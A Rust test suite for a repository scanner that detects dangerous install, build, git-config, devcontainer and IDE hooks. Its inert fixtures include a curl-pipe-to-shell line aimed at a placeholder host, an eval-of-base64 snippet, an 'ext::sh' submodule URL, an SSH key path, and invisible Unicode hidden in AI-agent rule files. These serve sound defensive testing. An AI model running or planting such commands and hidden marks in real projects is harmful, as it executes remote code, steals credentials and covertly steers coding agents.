//! Regression tests for the code-review fixes and the false-positive tuning (fix lane A).
//! Every fixture is written inline, synthetic and inert.

mod scan_repo_support;

use prebuild_guard::model::{Ecosystem, Origin, Severity};
use prebuild_guard::scan::{scan_path, ScanOptions};
use scan_repo_support::*;
use tempfile::TempDir;

const HOOK_PKG: &str = r#"{"scripts":{"postinstall":"node x.js"}}"#;
const EVAL_B64: &str = "// fixture\nconst s = atob(x); eval(s);\n";
const PIPE_SH: &str = "curl https://example.invalid/x | sh\n";

fn paths_with(result: &prebuild_guard::scan::ScanResult, rule: &str) -> Vec<String> {
    with_rule(result, rule)
        .iter()
        .map(|f| f.location.path.clone())
        .collect()
}

fn cargo_build_dir(root: &std::path::Path, rel: &str) {
    write(
        root,
        &format!("{rel}/CACHEDIR.TAG"),
        "Signature: 8a477f597d28d172789f06886806bc55\n",
    );
}

// ---- FileKind::BuildRs only for real package build scripts ----

#[test]
fn a_build_rs_module_is_not_a_build_script() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "idl/Cargo.toml",
        "[package]\nname = \"idl\"\nversion = \"0.1.0\"\n",
    );
    write(dir.path(), "idl/src/lib.rs", "pub mod build;\n");
    write(dir.path(), "idl/src/build.rs", "pub fn f() {}\n");
    write(
        dir.path(),
        "Cargo.toml",
        "[package]\nname = \"r\"\nversion = \"0.1.0\"\n",
    );
    write(dir.path(), "build.rs", "fn main() {}\n");
    write(dir.path(), "ws/Cargo.toml", "[workspace]\nmembers = []\n");
    write(dir.path(), "ws/build.rs", "fn main() {}\n");
    write(
        dir.path(),
        "off/Cargo.toml",
        "[package]\nname = \"off\"\nversion = \"0.1.0\"\nbuild = false\n",
    );
    write(dir.path(), "off/build.rs", "fn main() {}\n");
    let result = scan(dir.path());
    assert_eq!(
        paths_with(&result, "PG-RUST-001"),
        vec!["build.rs"],
        "{}",
        describe(&result)
    );
}

// ---- target/ and node_modules/ skipping ----

#[test]
fn dependency_scans_never_skip_target() {
    let dir = TempDir::new().unwrap();
    cargo_build_dir(dir.path(), "target");
    write(dir.path(), "target/debug/package.json", HOOK_PKG);
    let origin = Origin::Dependency {
        ecosystem: Ecosystem::Npm,
        name: "fixture".into(),
        version: "1.0.0".into(),
    };
    let result = scan_path(dir.path(), origin, &ScanOptions::default()).unwrap();
    assert_eq!(
        paths_with(&result, "PG-NPM-001"),
        vec!["target/debug/package.json"]
    );
    assert!(paths_with(&result, "PG-REPO-003").is_empty());
}

#[test]
fn skipped_build_dir_still_scans_build_time_and_lifecycle_files() {
    let dir = TempDir::new().unwrap();
    cargo_build_dir(dir.path(), "target");
    write(
        dir.path(),
        "Cargo.toml",
        "[package]\nname = \"f\"\nversion = \"0.1.0\"\nbuild = \"target/gen/b.rs\"\n",
    );
    write(dir.path(), "target/gen/b.rs", "mod helper;\nfn main() {}\n");
    write(dir.path(), "target/gen/helper.rs", format!("// {PIPE_SH}"));
    write(
        dir.path(),
        "package.json",
        r#"{"scripts":{"postinstall":"node target/hook.js"}}"#,
    );
    write(dir.path(), "target/hook.js", EVAL_B64);
    write(dir.path(), "target/unrelated.js", EVAL_B64);
    let result = scan(dir.path());
    assert_eq!(paths_with(&result, "PG-JS-201"), vec!["target/hook.js"]);
    assert_eq!(
        paths_with(&result, "PG-SHELL-001"),
        vec!["target/gen/helper.rs"],
        "{}",
        describe(&result)
    );
    expect_finding(&result, "PG-RUST-001", Severity::Info, "target/gen/b.rs");
    let skipped = expect_finding(&result, "PG-REPO-003", Severity::Low, "target");
    assert!(
        skipped
            .message
            .contains("skipped build directory target (5 files)"),
        "{}",
        skipped.message
    );
}

#[test]
fn skipped_node_modules_still_scans_lifecycle_targets() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "package.json",
        r#"{"scripts":{"postinstall":"node node_modules/fixture-dep/setup"}}"#,
    );
    write(dir.path(), "node_modules/fixture-dep/setup.js", EVAL_B64);
    write(dir.path(), "node_modules/fixture-dep/other.js", EVAL_B64);
    let result = scan(dir.path());
    assert_eq!(
        paths_with(&result, "PG-JS-201"),
        vec!["node_modules/fixture-dep/setup.js"]
    );
}

// ---- NUL bytes and the size limit ----

#[test]
fn text_with_nul_bytes_is_analysed_with_the_nuls_removed() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "install.sh",
        b"#!/bin/sh\n\0curl https://example.invalid/x |\0 sh\n",
    );
    let mut elf = b"\x7fELF\x02\x01\x01\0".to_vec();
    elf.extend_from_slice(PIPE_SH.as_bytes());
    write(dir.path(), "tool", &elf);
    let mut noise: Vec<u8> = (0..400u32).map(|i| (i * 37 % 256) as u8).collect();
    noise.extend_from_slice(PIPE_SH.as_bytes());
    write(dir.path(), "blob.sh", &noise);
    let result = scan(dir.path());
    assert_eq!(
        paths_with(&result, "PG-SHELL-001"),
        vec!["install.sh"],
        "{}",
        describe(&result)
    );
}

#[test]
fn text_above_the_size_limit_is_truncated_and_reported() {
    let dir = TempDir::new().unwrap();
    let mut big = String::from(PIPE_SH);
    big.push_str(&"x".repeat(200));
    write(dir.path(), "big.sh", &big);
    write(dir.path(), "package.json", HOOK_PKG);
    write(dir.path(), "x.js", format!("// {}\n", "y".repeat(200)));
    let opts = ScanOptions {
        max_file_bytes: 100,
        ..Default::default()
    };
    let result = scan_with(dir.path(), &opts);
    assert_eq!(paths_with(&result, "PG-SHELL-001"), vec!["big.sh"]);
    let low = expect_finding(&result, "PG-REPO-004", Severity::Low, "big.sh");
    assert_eq!(low.title, "File truncated for analysis");
    expect_finding(&result, "PG-REPO-004", Severity::Medium, "x.js");
}

// ---- npm lifecycle ----

#[test]
fn every_install_time_script_is_medium() {
    let dir = TempDir::new().unwrap();
    let scripts = [
        "preinstall",
        "install",
        "postinstall",
        "prepublish",
        "preprepare",
        "prepare",
        "postprepare",
    ];
    let mut obj = serde_json::Map::new();
    for s in scripts {
        obj.insert(s.into(), serde_json::Value::String("node x.js".into()));
    }
    let json = serde_json::json!({ "name": "f", "scripts": obj });
    write(
        dir.path(),
        "package.json",
        serde_json::to_string_pretty(&json).unwrap(),
    );
    let result = scan(dir.path());
    let found = with_rule(&result, "PG-NPM-001");
    assert_eq!(found.len(), scripts.len(), "{}", describe(&result));
    assert!(found.iter().all(|f| f.severity == Severity::Medium));
    for s in scripts {
        assert!(
            found.iter().any(|f| f.message.contains(&format!("`{s}`"))),
            "{s} missing"
        );
    }
}

#[test]
fn extensionless_lifecycle_targets_are_resolved() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "package.json",
        r#"{"scripts":{"preinstall":"node scripts/a","install":"node scripts/b && node scripts/c","postinstall":"node scripts/d"}}"#,
    );
    let big = format!("// {}\n", "y".repeat(600));
    for p in [
        "scripts/a.js",
        "scripts/b.cjs",
        "scripts/c.mjs",
        "scripts/d/index.js",
        "scripts/e.js",
    ] {
        write(dir.path(), p, &big);
    }
    let opts = ScanOptions {
        max_file_bytes: 300,
        ..Default::default()
    };
    // Truncation severity shows which files count as lifecycle targets.
    let result = scan_with(dir.path(), &opts);
    for p in [
        "scripts/a.js",
        "scripts/b.cjs",
        "scripts/c.mjs",
        "scripts/d/index.js",
    ] {
        expect_finding(&result, "PG-REPO-004", Severity::Medium, p);
    }
    expect_finding(&result, "PG-REPO-004", Severity::Low, "scripts/e.js");
}

#[test]
fn binding_gyp_next_to_package_json_is_medium() {
    let dir = TempDir::new().unwrap();
    write(dir.path(), "native/package.json", r#"{"name":"n"}"#);
    write(dir.path(), "native/binding.gyp", "{ 'targets': [] }\n");
    let result = scan(dir.path());
    let f = expect_finding(
        &result,
        "PG-NPM-003",
        Severity::Medium,
        "native/binding.gyp",
    );
    assert!(f.title.contains("binding.gyp"), "{}", f.title);
}

// ---- devcontainer ----

#[test]
fn devcontainer_on_create_and_update_content_are_medium() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        ".devcontainer/devcontainer.json",
        "{\n  \"onCreateCommand\": \"echo fixture\",\n  \"updateContentCommand\": [\"echo\", \"fixture\"]\n}\n",
    );
    let result = scan(dir.path());
    let found = with_rule(&result, "PG-IDE-002");
    assert_eq!(found.len(), 2, "{}", describe(&result));
    assert!(found.iter().all(|f| f.severity == Severity::Medium));
    assert_eq!(found[0].location.line, Some(2));
    assert_eq!(found[1].location.line, Some(3));
}

// ---- git config ----

#[test]
fn git_config_command_keys_are_high() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        ".git/config",
        "[core]\n\teditor = echo fixture\n\tgitProxy = echo fixture\n\tfsmonitor = true\n\
         [diff]\n\texternal = echo fixture\n[diff \"fx\"]\n\ttextconv = echo fixture\n\
         [merge \"fx\"]\n\tdriver = echo fixture\n[filter \"fx\"]\n\tprocess = echo fixture\n\
         [credential]\n\thelper = echo fixture\n[credential \"https://example.invalid\"]\n\thelper = echo fixture\n\
         [gpg]\n\tprogram = echo fixture\n[gpg \"ssh\"]\n\tprogram = echo fixture\n\
         [sequence]\n\teditor = echo fixture\n[core]\n\tfsmonitor = off\n",
    );
    let result = scan(dir.path());
    let found = with_rule(&result, "PG-GIT-004");
    let lines: Vec<u32> = found.iter().map(|f| f.location.line.unwrap()).collect();
    assert_eq!(
        lines,
        vec![2, 3, 6, 8, 10, 12, 14, 16, 18, 20, 22],
        "{}",
        describe(&result)
    );
    assert!(found.iter().all(|f| f.severity == Severity::High));
}

#[test]
fn git_config_includes_are_reported_and_followed() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        ".git/config",
        "[include]\n\tpath = ../tools/fixture.gitconfig\n[include]\n\tpath = ../tools/plain.gitconfig\n\
         [includeIf \"gitdir:~/work/\"]\n\tpath = ~/fixture.inc\n",
    );
    write(
        dir.path(),
        "tools/fixture.gitconfig",
        "[core]\n\tpager = echo fixture\n",
    );
    write(
        dir.path(),
        "tools/plain.gitconfig",
        "[user]\n\tname = fixture\n",
    );
    let result = scan(dir.path());
    let found = with_rule(&result, "PG-GIT-005");
    assert_eq!(found.len(), 3, "{}", describe(&result));
    let at = |line: u32| {
        found
            .iter()
            .find(|f| f.location.line == Some(line))
            .unwrap()
    };
    assert_eq!(at(2).severity, Severity::High);
    assert!(at(2).message.contains("core.pager"), "{}", at(2).message);
    assert_eq!(at(4).severity, Severity::Medium);
    assert_eq!(at(6).severity, Severity::Medium);
}

#[test]
fn embedded_bare_repository_is_read_like_dot_git() {
    let dir = TempDir::new().unwrap();
    write(dir.path(), "vendor/evil/HEAD", "ref: refs/heads/main\n");
    write(dir.path(), "vendor/evil/objects/.keep", "");
    write(dir.path(), "vendor/evil/refs/heads/.keep", "");
    write(
        dir.path(),
        "vendor/evil/config",
        "[core]\n\tfsmonitor = echo fixture\n",
    );
    write(dir.path(), "vendor/evil/hooks/post-checkout", "#!/bin/sh\n");
    write(
        dir.path(),
        "vendor/evil/hooks/pre-push.sample",
        "#!/bin/sh\n",
    );
    write(
        dir.path(),
        "plain/config",
        "[core]\n\tfsmonitor = echo fixture\n",
    );
    let result = scan(dir.path());
    assert_eq!(
        paths_with(&result, "PG-GIT-004"),
        vec!["vendor/evil/config"]
    );
    assert_eq!(
        paths_with(&result, "PG-GIT-001"),
        vec!["vendor/evil/hooks/post-checkout"]
    );
}

#[test]
fn dot_git_file_gitdir_is_followed_inside_the_root() {
    let dir = TempDir::new().unwrap();
    write(dir.path(), "sub/.git", "gitdir: ../.git/modules/sub\n");
    write(
        dir.path(),
        ".git/modules/sub/config",
        "[core]\n\tsshCommand = echo fixture\n",
    );
    write(
        dir.path(),
        ".git/modules/sub/hooks/post-merge",
        "#!/bin/sh\n",
    );
    write(dir.path(), "other/.git", "gitdir: /definitely/outside\n");
    let result = scan(dir.path());
    assert_eq!(
        paths_with(&result, "PG-GIT-004"),
        vec![".git/modules/sub/config"],
        "{}",
        describe(&result)
    );
    assert_eq!(
        paths_with(&result, "PG-GIT-001"),
        vec![".git/modules/sub/hooks/post-merge"]
    );
}

#[test]
fn lfs_filter_is_info() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        ".gitattributes",
        "*.bin filter=lfs diff=lfs merge=lfs -text\n",
    );
    let result = scan(dir.path());
    expect_finding(&result, "PG-GIT-002", Severity::Info, ".gitattributes");

    write(
        dir.path(),
        ".git/config",
        "[filter \"lfs\"]\n\tsmudge = echo fixture\n",
    );
    let result = scan(dir.path());
    expect_finding(&result, "PG-GIT-002", Severity::High, ".gitattributes");
}

// ---- hidden Unicode ----

#[test]
fn tag_characters_and_other_invisible_marks_are_detected() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "notes.md",
        "a\u{E0041}b\nc\u{061C}d\ne\u{180E}f\ng\u{E007F}h\n",
    );
    let result = scan(dir.path());
    let found = with_rule(&result, "PG-AI-002");
    assert_eq!(found.len(), 4, "{}", describe(&result));
    for f in &found {
        let snip = f.snippet.as_deref().unwrap();
        assert!(snip.contains("<U+"), "{snip}");
    }
}

#[test]
fn zero_width_joiner_inside_an_emoji_sequence_is_not_reported() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "src/emoji.rs",
        "// \u{1F468}\u{200D}\u{1F9B0} and \u{2764}\u{FE0F}\u{200D}\u{1F525} and \u{1F469}\u{1F3FD}\u{200D}\u{1F4BB}\n",
    );
    write(dir.path(), "src/hidden.rs", "// a\u{200D}b\n");
    let result = scan(dir.path());
    assert_eq!(paths_with(&result, "PG-AI-002"), vec!["src/hidden.rs"]);
}

#[test]
fn cline_rules_folder_and_cursor_mdc_rules_are_agent_files() {
    let dir = TempDir::new().unwrap();
    for rel in [
        ".clinerules/01-style.md",
        ".cursor/rules/fixture.mdc",
        "pkg/.cursor/rules/nested/x.mdc",
    ] {
        write(dir.path(), rel, "fixture\u{200B}text\n");
    }
    write(dir.path(), ".cursor/notes.md", "fixture\u{200B}text\n");
    let result = scan(dir.path());
    for rel in [
        ".clinerules/01-style.md",
        ".cursor/rules/fixture.mdc",
        "pkg/.cursor/rules/nested/x.mdc",
    ] {
        expect_finding(&result, "PG-AI-002", Severity::High, rel);
    }
    expect_finding(&result, "PG-AI-002", Severity::Medium, ".cursor/notes.md");
}

// ---- false-positive tuning ----

#[test]
fn download_pipe_in_ci_and_dockerfiles_is_medium_shell_002_and_docs_never_match() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        ".github/workflows/ci.yml",
        format!("run: {PIPE_SH}"),
    );
    write(dir.path(), "Dockerfile", format!("RUN {PIPE_SH}"));
    write(
        dir.path(),
        "docker/app.dockerfile",
        format!("RUN {PIPE_SH}"),
    );
    write(dir.path(), "Makefile", format!("all:\n\t{PIPE_SH}"));
    write(dir.path(), "README.md", format!("    {PIPE_SH}"));
    write(dir.path(), "docs/install.txt", PIPE_SH);
    let result = scan(dir.path());
    assert_eq!(paths_with(&result, "PG-SHELL-001"), vec!["Makefile"]);
    let medium = with_rule(&result, "PG-SHELL-002");
    let mut paths: Vec<&str> = medium.iter().map(|f| f.location.path.as_str()).collect();
    paths.sort();
    assert_eq!(
        paths,
        vec![
            ".github/workflows/ci.yml",
            "Dockerfile",
            "docker/app.dockerfile"
        ]
    );
    assert!(medium.iter().all(|f| f.severity == Severity::Medium));
}

fn elf() -> Vec<u8> {
    let mut elf = b"\x7fELF\x02\x01\x01".to_vec();
    elf.resize(64, 0);
    elf
}

#[test]
fn executables_are_low_unless_something_runs_them() {
    let dir = TempDir::new().unwrap();
    write(dir.path(), "tests/fixtures/program.so", elf());
    write(dir.path(), ".git/hooks/pre-commit", elf());
    write(dir.path(), "bin/postinstall-tool", elf());
    write(
        dir.path(),
        "package.json",
        r#"{"scripts":{"postinstall":"./bin/postinstall-tool"}}"#,
    );
    write(dir.path(), "bin/dc-tool", elf());
    write(
        dir.path(),
        ".devcontainer/devcontainer.json",
        r#"{"postCreateCommand": "bin/dc-tool --init"}"#,
    );
    write(dir.path(), "bin/task-tool", elf());
    write(
        dir.path(),
        ".vscode/tasks.json",
        r#"{"version":"2.0.0","tasks":[{"label":"t","command":"${workspaceFolder}/bin/task-tool"}]}"#,
    );
    let result = scan(dir.path());
    expect_finding(
        &result,
        "PG-BIN-001",
        Severity::Low,
        "tests/fixtures/program.so",
    );
    for p in [
        ".git/hooks/pre-commit",
        "bin/postinstall-tool",
        "bin/dc-tool",
        "bin/task-tool",
    ] {
        expect_finding(&result, "PG-BIN-001", Severity::Medium, p);
    }
}

#[test]
fn secret_store_rule_is_low_and_skips_comment_lines() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "src/a.rs",
        "// reads ~/.ssh/id_rsa in the docs\n  # ~/.ssh\n * id_rsa\n/* id_rsa */\nlet p = \"~/.ssh/id_rsa\";\n",
    );
    let result = scan(dir.path());
    let found = with_rule(&result, "PG-SEC-001");
    assert!(!found.is_empty(), "{}", describe(&result));
    assert!(found.iter().all(|f| f.location.line == Some(5)));
    assert!(found.iter().all(|f| f.severity == Severity::Low));
}

#[test]
fn system_prompt_is_not_a_prompt_injection_phrase() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "app.ts",
        "// fixture\nconst systemPrompt = 'the system prompt for the assistant';\n",
    );
    let result = scan(dir.path());
    assert!(with_rule(&result, "PG-AI-001").is_empty());
}

// ---- manifests are parsed in full, up to their own cap ----

#[test]
fn a_3_mb_package_json_with_a_postinstall_at_the_end_is_parsed() {
    let dir = TempDir::new().unwrap();
    let json = format!(
        "{{\"name\":\"f\",\"description\":\"{}\",\n\"scripts\":{{\"postinstall\":\"node hook.js\"}}}}\n",
        "x".repeat(3_000_000)
    );
    write(dir.path(), "package.json", json);
    // Larger than max_file_bytes too, so PG-REPO-004 shows whether it is a lifecycle target.
    write(
        dir.path(),
        "hook.js",
        format!("// {}\n", "y".repeat(2_100_000)),
    );
    let result = scan(dir.path());
    let f = expect_finding(&result, "PG-NPM-001", Severity::Medium, "package.json");
    assert_eq!(f.location.line, Some(2));
    expect_finding(&result, "PG-REPO-004", Severity::Medium, "hook.js");
    assert_eq!(paths_with(&result, "PG-REPO-004"), vec!["hook.js"]);
}

#[test]
fn every_structural_manifest_is_read_past_max_file_bytes() {
    let dir = TempDir::new().unwrap();
    let pad = format!("# {}\n", "p".repeat(5000));
    write(
        dir.path(),
        "Cargo.toml",
        format!("{pad}[package]\nname = \"f\"\nbuild = \"tools/gen.rs\"\n"),
    );
    write(dir.path(), "tools/gen.rs", "fn main() {}\n");
    write(
        dir.path(),
        ".gitmodules",
        format!("{pad}[submodule \"x\"]\n\turl = ext::sh -c fixture\n"),
    );
    write(
        dir.path(),
        ".gitattributes",
        format!("{pad}*.dat filter=fx\n"),
    );
    // Over the old fixed 1 MB limit for the config that defines the filter.
    let big_pad = format!("# {}\n", "p".repeat(1_100_000));
    write(
        dir.path(),
        ".git/config",
        format!("{big_pad}[filter \"fx\"]\n\tsmudge = echo fixture\n"),
    );
    let json_pad = "x".repeat(5000);
    write(
        dir.path(),
        ".vscode/tasks.json",
        format!(
            "{{\"pad\":\"{json_pad}\",\n\"tasks\":[{{\"label\":\"t\",\"command\":\"echo\",\"runOptions\":{{\"runOn\":\"folderOpen\"}}}}]}}\n"
        ),
    );
    write(
        dir.path(),
        ".devcontainer/devcontainer.json",
        format!("{{\"pad\":\"{json_pad}\",\n\"initializeCommand\":\"echo fixture\"}}\n"),
    );
    write(
        dir.path(),
        "package-lock.json",
        format!("{{\"pad\":\"{json_pad}\"}}\n"),
    );
    write(dir.path(), "Cargo.lock", format!("{pad}version = 4\n"));
    let opts = ScanOptions {
        max_file_bytes: 1000,
        ..Default::default()
    };
    let result = scan_with(dir.path(), &opts);
    expect_finding(&result, "PG-RUST-001", Severity::Info, "tools/gen.rs");
    expect_finding(&result, "PG-GIT-003", Severity::High, ".gitmodules");
    expect_finding(&result, "PG-GIT-002", Severity::High, ".gitattributes");
    expect_finding(&result, "PG-IDE-001", Severity::High, ".vscode/tasks.json");
    expect_finding(
        &result,
        "PG-IDE-002",
        Severity::High,
        ".devcontainer/devcontainer.json",
    );
    assert!(
        paths_with(&result, "PG-REPO-004").is_empty(),
        "{}",
        describe(&result)
    );
}

#[test]
fn a_manifest_above_its_cap_is_high_and_other_text_stays_low() {
    let dir = TempDir::new().unwrap();
    write(
        dir.path(),
        "package.json",
        format!("{{\"d\":\"{}\"}}\n", "x".repeat(3000)),
    );
    write(dir.path(), "notes.txt", "n".repeat(3000));
    let opts = ScanOptions {
        max_file_bytes: 1000,
        max_manifest_bytes: 2000,
        ..Default::default()
    };
    let result = scan_with(dir.path(), &opts);
    let f = expect_finding(&result, "PG-REPO-004", Severity::High, "package.json");
    assert!(f.message.contains("2000 bytes"), "{}", f.message);
    expect_finding(&result, "PG-REPO-004", Severity::Low, "notes.txt");
    assert_eq!(ScanOptions::default().max_manifest_bytes, 16_000_000);
}
